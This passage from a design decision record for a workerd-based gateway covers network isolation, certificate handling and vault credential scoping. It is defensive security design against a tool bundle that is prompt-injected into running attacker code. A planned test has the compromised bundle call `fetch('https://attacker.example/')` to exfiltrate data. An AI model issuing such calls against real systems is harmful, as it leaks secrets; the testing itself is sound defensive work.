   two stands for all that workerd reads: the amendment of that date, (6).)*

### Decision

**The gateway's config declares `internet` once, as the schema writes the
service workerd defines itself.** `config.capnp` writes it, the render
copies it, and Inv 22 holds each rendered config to it: the service,
evaluated, equals the schema's definition, evaluated. A difference is
refused at the path where the two differ, so the rail lists no field. That
refuses a wider allow list, a `deny` list, an allow list left to the
schema's default, TLS options that trust no authority, a certificate the
config carries, a client certificate, another protocol version, a cipher
list, and any field a later workerd adds. A config that declares no
`internet` is refused too. workerd would define one, and what the gateway
reaches would then be for the workerd that runs the file to say, and not
for the file.

**A hypervisor-tier Worker's global outbound is `internet`, named plainly,
or the no-network Worker.** Inv 22 reads it for every hypervisor-tier
Worker in a rendered config. Named plainly is the designator with no
entrypoint and no props: the request goes to the service as declared.
Another network service, an address, or a Worker of the config's is
refused. A peer is reached through a binding bound to a connection
([ADR-0075](0075-one-graph.md) §13).

*Amended 2026-12-30:* the declaration says which of the two it is
([ADR-0078](0078-needs-are-declared-once-every-placement-provides-them.md) §10).
The template leaves the gateway's empty. The render writes `internet` where the
gateway's bundle declares that it calls hosts outside the cluster, and the
no-network Worker where it does not. Inv 22 then refuses a config that names a
network service anywhere, by a binding or from another service too.

**Each place says where its certificates are.** workerd checks a server
against the certificates of the place it runs in. No config carries them,
and they are renewed with the place.

- *The image* lists `ca-certificates-bundle`, and names that package's file
  by `SSL_CERT_FILE` in its own environment (`apko.yaml`). The amendment
  above says the image sets `CLOISTER_DATA` and nothing else; it now sets
  this too. It is the image's statement of where its file is, and not a
  value a placement writes.
- *A placement* writes neither variable. `placedEnvRows` is unchanged, and
  the render still refuses an env row that no binding reads.
- *`task serve:local`* hands workerd the shell's `SSL_CERT_FILE` and
  `SSL_CERT_DIR`, each when it is set and not empty, and still nothing else
  of the shell's. A host that keeps its certificates elsewhere than the
  built-in paths says so by these two, to every program that reads them.
  The 2026-12-10 note above had the run leave them out. With no TLS in the
  config, they changed nothing then.

### What holds it

- **Inv 22** (`lint/bundle-isolation.mjs`) holds the first two decisions on
  every cluster directory's rendered config, and says how many
  hypervisor-tier Workers it read.
- `lint/test/bundle-isolation.test.mjs` has the rail refuse each difference
  above at its path, a config with no `internet` and one with two, a
  rendered file that differs from a right template, and each other global
  outbound. It holds the shipped tree.
- `lint/test/workerd-config.test.mjs` holds the definition the rail
  compares with to the schema's own text.
- `lint/test/workerd-outbound-tls.test.mjs` runs (1) and (3) on servers
  whose certificates are made for the run (`lint/lib/x509.mjs`; no key is
  committed), and watches (4) where workerd's system calls can be watched,
  which CI requires. It holds `apko.yaml` to naming a file by
  `SSL_CERT_FILE` and listing the bundle's package, and the package's own
  test (`melange.yaml`) to asking for that file.
- `dev/test/serve-local.test.mjs` holds what the run hands on to the two
  variables.

### What is still open

- **Nothing builds the image in CI.** That `ca-certificates-bundle` puts a
  file where `apko.yaml` names one is what the package's test checks, and
  no job runs `melange test`. No test asks a built image for an `https://`
  URL. The exit is a job that builds the image and runs it.
- **An authority of a deployment's own.** A deployment whose upstream is
  signed by a private authority has no declared way to trust it.
  `tlsOptions.trustedCertificates` is the config's way, and Inv 22 refuses
  it until the declaration can name the certificates and the render writes
  them: a schema field, and a decision of its own.
- **Which public address.** Inv 22 holds the service's shape. `allow =
  ["public"]` is every public address, so which upstream a request goes to
  is held where the request is made: the vault sends a credential to the
  upstream it was stored for (ADR-0082), and the boundary that ADR names as
  its north star is not built.
- **What `goodDefault` is.** The service's `minVersion` is the schema's
  default, which names no version. The oldest protocol version workerd
  accepts is the pinned workerd's to say.

## Amendment 2027-01-01 — an update of workerd is read by what it gives a Worker of a date that has been read

The pinned workerd moved from 1.20260511.1 to 1.20261217.1
([ADR-0001](0001-workerd-mcp-gateway.md), amended the same day). The amendments
above say what was watched of the first. This one says what the second does
otherwise, and how an update is read from now on.

### What workerd does

1. **It tells a Worker of every flag it has**, 218 of them, the experimental
   ones too, whether or not the Worker sets `experimental`. So the rail asks one
   Worker of each date (`flagsAt`, `lint/lib/workerd-flags.mjs`).
2. **What it turns on at a date is what the release before did, and a later date
   turns on more.** At `2025-01-01`, the date of each Worker here, 43 flags are
   on. At `2026-05-11`, the date of the package before, 83 are: the ones the
   list has. At `2026-12-17`, this package's, 129 are, and nobody has read 46 of
   them.
3. **It gives a Worker some things whatever its date.** There is one more
   global, `QuotaExceededError`, and `ctx` has `abort()`, `access`,
   `mapVirtualHost()` and the members of `tracing`. `mapVirtualHost()` takes the
   stub of a service the Worker is bound to and gives a name for it, by which
   that Worker's own `connect()` reaches what the stub does. It makes no way
   out: another Worker that asks for the name reaches its own global outbound.
4. **A Worker can end the process it runs in.** `abortIsolate()`, of the module
   `cloudflare:workers`, does, and took `experimental` before. In both releases
   memory that a Worker takes without end does too, and a loop without an end
   keeps every other Worker in the process from running. workerd's help says of
   it: "workerd is not a hardened sandbox; run untrusted code in a VM."
5. **It sends what its Workers do to a collector that its environment names.**
   Given `OTEL_EXPORTER_OTLP_ENDPOINT`, workerd posts there each request its
   Workers make, with its whole URL, each span they open and each line they log,
   whatever way out they have. Where the config says anything of `tracing`, it
   ignores the variable, and says so.
6. **It reads the certificates it trusts once, as it starts, and does not start
   where it finds none.** Given `SSL_CERT_FILE` it reads that file and no other.
   Given `SSL_CERT_DIR` it reads each file of that directory, whatever its name.
   Given both it trusts what either holds. Given neither it looks in the places
   systems keep them.
7. **Its config says more, and its modules are of other kinds.** `Config` has
   `cluster`, `tracing` and `shutdownDelayMs`. A module may be one that workerd
   brings (`bundled`), with `--experimental`. The Python requirement is retired,
   and a Worker with one does not start.

### Decision

**The list of flags is held at a date of this repository's own.** It was held at
the date the package names, so each update waited until somebody had read every
flag that the newer date turns on, 46 for this one, though no Worker here is of
that date. Which flags a Worker runs under follows from its date alone (2). So
the list is held at the newest date whose flags have all been read (`READ_DATE`,
`lint/lib/workerd-run.mjs`), by the same test, both ways, asked of the pinned
workerd. Inv 1 refuses a later date as before, for each flag it turns on that
nobody has read. An update needs no reading, and a later date for a Worker does.
What a release gives a Worker whatever its date is for the tests to watch, on
the release that is pinned: its global scope, its `ctx`, `navigator`, and each
way it has of asking.

**The gateway's config names no collector, and says so: `tracing = ()`.** The
URL of a request the vault makes can hold the credential, where the service is
declared with `queryParam`
([ADR-0082](0082-one-credential-injection-applied-by-the-vault-as-declared.md)).
Left out of the config, where a trace goes would be for whoever sets the
environment to say. Each launcher could leave the variable out of what it gives
workerd, and the next one could forget to. The config is the one thing each of
them starts, so the template says it, and Inv 21 holds every rendered config to
it: a config that leaves `tracing` out is refused, and so is one that says
anything in it.

**Nothing changes in who names the certificates.** The image names its file, and
a host its own, as the amendment of 2026-12-20 has it. A host that has none gets
no gateway now, where it had one whose every `https://` request failed.

### What holds it

- `lint/test/workerd-flags.test.mjs` holds (1) and (2), what (3) adds, and what
  `mapVirtualHost()` reaches and for whom.
- `lint/test/workerd-start.test.mjs` runs (5), for a Worker held to the
  no-network Worker, with and without `tracing = ()`.
  `lint/test/bundle-isolation.test.mjs` has Inv 21 refuse a config that leaves
  it out and each that says more, and refuse the fields and the kinds of module
  of (7).
- `lint/test/workerd-outbound-tls.test.mjs` runs (6), and watches which files
  workerd asks for.
- `dev/test/worker-test-config.test.mjs` holds that the worker tests' own
  workerd is given no collector that a developer's shell names.

### What is still open

- **The 46 flags of (2).** They are read when a Worker is to have a later date.
- **A Worker can end its process (4).** No cluster shipped here runs a
  cluster-tier Worker inside the gateway's host. In one that did, the gateway
  would stop with it. A program that the gateway must outlive is placed as a
  bundle of its own
  ([ADR-0089](0089-workerd-is-a-runtime-inside-a-placed-bundle.md)).
- **A collector an operator wants.** It would be declared in `cluster.toml` and
  written into `tracing`, once no URL that holds a credential reaches it.

## Context

[ADR-0010](0010-vault-and-bundle-clusters.md) proposed **vault slices as
the capability primitive** — a bundle gets a token scoped to a specific
slice of vault, not the unrestricted vault. The security claim being
made: *even if a bundle is fully compromised (prompt-injected into
running attacker code), it can only exfil what its slice grants — not
the whole vault.*

### What "compromised" means here

The threat model assumes complete attacker control of the bundle's V8
isolate: the attacker can call any binding the bundle has, manipulate
its heap, and run arbitrary JS. **The substrate's guarantee is not
that the bundle behaves; it's that the things the bundle CANNOT do
are the things that matter for confidentiality.** A "good" bundle
and a "compromised" bundle are indistinguishable from the substrate's
side — both can only reach what their bindings + slice grants permit.

This is the inversion that makes the slice-grant model work: we don't
authenticate behavior, we constrain reachability. The same security
property holds against a buggy bundle, a malicious bundle, a prompt-
injected bundle, and a benign bundle.

ADR-0010 sat in **Proposed** status from 2026-05-08 through 2026-05-10
because the implementation wasn't specified. What "slice grant" means
in operational terms — token format, sealing primitive, mint authority,
verification path — was an open design space. cloister-74ce00 (the
prompt-injection failure-mode demo) was filed against it; both stalled.

What changed:

1. **The vault primitive is already lifted into cloister** — `vault/`
   (per `cloister-9ad9eb`, closed 2026-05-09). It carries envelope
   encryption (HKDF + AES-256-GCM, DEK/KEK split), audience-pinned
   tokens, per-credential glob-pattern access lists, plaintext-stays-
   in-DO proxying, and an adversarial test corpus (see
   `vault/src/__tests__/vault-adversarial.test.ts`). The primitive
   doesn't need to be reinvented.

2. **notme/009 (identity-gated-runtime) already specifies the
   enforcement model** — and it's not a new crypto primitive. It's
   V8-isolate sandboxing combined with workerd's `globalOutbound`
   omission. The "compromised bundle" cannot reach the network, cannot
   read the filesystem, and cannot read other Workers' memory because
   the runtime makes those operations not-defined for that isolate.
   Its *only* exit is a service binding to a Worker that gates access.
   *(Corrected 2026-12-05: omitting `globalOutbound` does not do this. See
   the amendment at the top.)*

This ADR ratifies that the second observation is the right answer
*for cloister*, and writes down how the prompt-injection demo
(cloister-74ce00) is structured against existing primitives.

## Decision

A compromised tool bundle in cloister is held by the **same
substrate-level enforcement notme/009 specifies**, applied within
cloister's workerd config:

| Layer | What it does | Reference |
|---|---|---|
| **V8 isolate boundary** | Tool-bundle worker has a separate heap from the gateway / vault / notme workers. Cannot read their memory regardless of attacker JS. | workerd-native; same mechanism CF Workers uses for multi-tenant edge. |
| **`globalOutbound` is the no-network Worker** | `fetch()` and `connect()` exist and reach nothing: workerd hands each request to a Worker that answers it and has no way out of its own. No network exit. *(Corrected 2026-12-05. This row said "`globalOutbound` not set: `fetch()` is `undefined`", which workerd does not do. See the amendment at the top.)* | `cli/lib/cluster/workerd-no-network.mjs`; lint Inv 1. |
| **No disk bindings** | No filesystem read/write. No SQLite. No DO. The isolate has heap and message ports — that's it. | `config.capnp` Worker entry has no `durableObjectStorage`, no `disk` bindings. *(Held since 2026-12-05: lint Inv 1 refuses the Durable Object declarations, Inv 17 the binding, and Inv 4 a service binding to a disk.)* |
| **Service binding as syscall** | The *only* outbound channel is a service binding to vault (or another gated worker). All exits are mediated. | workerd-native; same RPC mechanism the existing `NOTME` binding uses today. |
| **Vault per-credential access control** | Vault checks the caller's identity (from the service-binding context) against the credential's `allowedSubs` glob list. A call out of its slice gets the 404 a service the vault does not hold gets. *(Corrected 2026-12-29. This row said 403; the two are answered alike since `cloister-aa9376`.)* | `vault/src/vault.ts` `checkAccess`; tested in `vault-adversarial.test.ts`. |
| **Plaintext never crosses RPC** | Vault decrypts credentials *inside the DO* and performs upstream fetches from there. The bundle gets the proxied response, never the credential bytes. | `src/vault-store.ts` `proxyRequest`, a method of the Durable Object. *(Corrected 2026-12-29. This row named `vault/src/worker.ts`.)* |

What's **NOT** part of this model:

- **No new cryptographic envelope.** Slice grants are not signed
  tokens; they are not a new key format; they are not a JWS / COSE /
  capnp envelope. They are entries in vault's `allowedSubs` field,
  enforced when a bundle calls vault. The cryptographic primitive
  already exists (the bundle's identity, from the service-binding
  caller context, plus vault's signed access tokens for external
  callers).

- **No manifest schema change.** ADR-0010 sketched a `vaultSlice`
  field on `Bundle` in the manifest schema. We *don't need it* for
  the substrate-enforcement claim to hold — `cluster.capnp` doesn't
  declare what bundles can access vault; *workerd's bindings* declare
  it (a tool-bundle Worker either has the `VAULT` service binding or
  it doesn't, and if it does, vault's `allowedSubs` decides which
  slices). The manifest stays focused on routing + topology; capability
  enforcement is at the workerd config layer.

- **No Interlace lease-cert involvement for in-cluster vault access.**
  Lease certs are the *outside* wire (cloister-router ↔ external peers,
  per ADR-0007). In-cluster bundle ↔ vault is *inside* the trust
  boundary (per ADR-0005's 2026-04-30 amendment — "no AEAD inside the
  trust boundary"). The substrate enforces; cryptography would be
  ceremony.

The above is a deliberate *simplification* of ADR-0010's proposal. The
original ADR sketched slice tokens as signed envelopes minted by the
master and presented as request headers. That would have worked, but
it duplicates the V8-isolate guarantee with a slower cryptographic
check. The substrate gives the stronger guarantee for free.

## The prompt-injection demo (cloister-74ce00)

With this model, the demo is concrete:

1. **Set up vault** with two credentials, distinguishable `allowedSubs`:
   - `service: "test-app-config"`, `allowedSubs: ["bundle:test-app:*"]`
   - `service: "github-pat"`,      `allowedSubs: ["bundle:trusted-tool:*"]`
2. **Define two tool-bundle Workers** in the test workerd config:
   - `compromised-tool` — identity `"bundle:test-app:malicious"`. Has
     `VAULT` service binding. Its `globalOutbound` is the no-network
     Worker *(corrected 2026-12-05: this said "has no `globalOutbound`")*.
     Has *no* disk, *no* DO storage. Mimics "JS bundle running attacker
     code."
   - `trusted-tool` — identity `"bundle:trusted-tool:probe"`. Same
     restrictions, different identity.
3. **Exercise the failure modes**:
   - `compromised-tool` calls `env.VAULT.proxy("test-app-config", ...)`
     → succeeds (in-slice).
   - `compromised-tool` calls `env.VAULT.proxy("github-pat", ...)`
     → **403 forbidden** at the vault layer. The credential bytes
     never enter the compromised isolate's heap.
   - `compromised-tool` attempts `fetch("https://attacker.example/")`
     → the no-network Worker's 403. Nothing is looked up or dialled. No
     network exit. *(Corrected 2026-12-05: this said "`TypeError: fetch is
     not defined`".)*
   - `compromised-tool` attempts to read `env.VAULT_KEK_SECRET` directly
     → that env var is on the *vault Worker's* binding map, not the
     compromised-tool's. Returns `undefined`.

Each step is one vitest assertion against the running workerd. The
demo lives at `test/security/prompt-injection.test.ts` and ships in
cloister's test gate.

## Threat-model impact

`docs/security/threat-model.md` §10 ("substrate analysis") already
classifies seams as hypervisor-tier vs cluster-tier per ADR-0011.
This ADR clarifies *one specific seam*: the bundle ↔ vault edge. It
sits at the **substrate-vs-bundle boundary** with V8 isolate as the
gate. Add a §10.x entry referencing this ADR + the demo's location.

The §13 priority list can drop the "vault-slice primitive needed"
item once the demo lands. The primitive *is* the workerd config plus
vault's existing access-control — both already exist.

## Consequences

**Good**:

- ADR-0010's security claim becomes load-bearing: there's a working
  demo proving the substrate boundary holds. The §10 classification
  cites real code, not aspirational design.
- No new crypto primitive to maintain. Slice grants ride existing
  vault access-control plus workerd's isolate model.
- The work to close cloister-74ce00 collapses from "design + build
  vault DO + design slice tokens + integrate with lease + write demo"
  (multi-session) to "write the workerd config for two test bundles
  + write the assertions" (single session).

**Neutral**:

- ADR-0010 stays Proposed for the *manifest-side* concerns (e.g.
  whether `Bundle.vaultSlice` should still exist as a manifest hint
  for tooling — not for enforcement). Bumping it would be premature
  until that decision is needed.
- The `cluster.capnp` schema doesn't need to grow a `vaultSlice`
  field. If a future ADR needs to surface vault wiring at the manifest
  layer (e.g. for `task cluster:emit` to generate the right service
  bindings), that ADR can re-open the question.

**Cost**:

- The demo lives in `test/security/` and depends on workerd's test
  harness handling multiple-isolate configs. Existing tests already
  do this (the leyline-net edge integration tests, for instance).
- Reviewers used to capability-token systems will need to read this
  ADR to understand why cloister *doesn't* mint slice tokens. The
  V8-isolate model is the answer; document the answer prominently.

## References

- **notme/docs/design/009-identity-gated-runtime.md** — the original
  specification of V8-isolate-as-sandbox with service-binding-as-only-
  exit. cloister adopts the model verbatim within its own workerd
  config.
- **notme/docs/design/007-secretless-local-proxy.md** — companion
  doc on why credentials shouldn't traverse the agent's process at
  all. The vault DO embodies this for cloister.
- **ADR-0005** (2026-04-30 amendment) — "no AEAD inside the trust
  boundary". Vault sits inside; service-binding RPC suffices.
- **ADR-0007** — lease substrate on the *outside* wire. Distinct from
  this ADR's *inside* wire concern.
- **ADR-0010** — the parent ADR; stays Proposed for manifest-layer
  vault concerns this ADR doesn't resolve.
- **ADR-0011** — three-criterion test. Vault is hypervisor-tier
  (mediates / multi-bundle blast / singleton). Compromised tool
  bundles are cluster-tier (don't mediate; per-bundle blast).
- **`cloister/vault/`** — the lifted vault primitive (per
  cloister-9ad9eb, closed 2026-05-09).
- **`cloister-74ce00`** — the prompt-injection demo, the test this
  ADR enables.

## Amendment 2026-05-11 (cloister-26546a) — layered cross-bundle isolation

### Context

The original Decision puts cross-bundle isolation at the **binding
layer**: each bundle is wired to a distinct vault DO via its own
`env.VAULT_STORE.idFromName(...)` namespace, and the manifest grants
are the load-bearing thing. If the manifest is correct, bundles
cannot reach each other's vault data — the binding mediates.

A review of cloister-0854b7 surfaced a follow-up: *inside* a single
vault DO, the `credentials` table had a flat namespace keyed solely by
the caller-supplied `service` string. `allowedSubs` gated READS at
`proxyRequest` time, but the WRITE side accepted any `service` value.
If two bundles were ever wired to the same vault DO (a manifest
mistake, or a transitional shared-binding configuration), bundle A
could call `putCredential("foo", …)` and clobber bundle B's slot.

The original ADR took the binding layer as sufficient. The follow-up
asked: what's the next line of defense if the manifest is wrong?

### Decision

Make the SQL-row layer a defense-in-depth peer to the binding layer.
The vault DO's `credentials` table now has a composite primary key
`(subject_fp, service)`, where `subject_fp` is the verified caller's
cert fingerprint (`VerifiedLease.peerFp` from the lease pipeline; the
same identity tracked across the lease + attestation chain). Every
RPC method on `VaultStoreRpc` takes a `subjectFp` argument that the
DO refuses to accept as caller-controlled — the router (the only
caller today) threads it from post-verify lease state.

The two-layer model:

| Layer | Mechanism | Enforced by | What it covers |
|---|---|---|---|
| **Binding (which DO instance)** | `env.VAULT_STORE.idFromName(...)` returns distinct IDs per bundle | manifest + workerd config (syscall layer) | Bundles wired to different namespaces cannot reach each other's DOs at all. Primary gate. |
| **SQL row (which row inside a DO)** | Composite PK `(subject_fp, service)` filters every read/write/delete/list | the DO's SQLite schema | Even if two callers share a binding (manifest mistake), they cannot read or overwrite each other's credential rows. Defense-in-depth. |

**If the manifest is correct, the SQL layer is unreachable for
cross-bundle traffic. If the manifest is wrong, the SQL layer is the
next line of defense.** Both layers fail closed independently — an
attacker who breaches one still faces the other.

### Migration

Vault is pre-1.0 and has no production data; no in-cluster bundles
call it yet (the only caller is cloister-router itself, gateway-
internal). The schema change is destructive: a constructor-time
PRAGMA `table_info` check drops a legacy single-PK `credentials`
table if one exists from prior workerd runs. Documented in the
`src/vault-store.ts` file header.

### Tests

- `test/vault-store.test.ts` — SQL-layer invariants (subject_fp
  filter on read/write/delete/list/proxyRequest) inside a single DO.
- `test/vault/multi-tenant-isolation.test.ts` — both layers:
  - `idFromName(A) !== idFromName(B)` and the resulting stubs reach
    independent storage (binding layer);
  - `(subject_fp, service)` filter inside a deliberately shared DO
    (SQL layer);
  - composite scenario: forged `subject_fp` + manifest mistake +
    failed `allowedSubs` glob → no plaintext leak.
- Threat model row §11.V.1 (added in this amendment) maps the
  intra-DO write-collision invariant to the multi-tenant-isolation
  test.

### References

- `cloister-26546a` — bead driving the amendment.
- `src/vault-store.ts` (top-of-file comment block) — operational
  description of the layered model.
- `docs/security/threat-model.md` §11 row V.1 — test contract for
  the intra-DO write-collision attack.
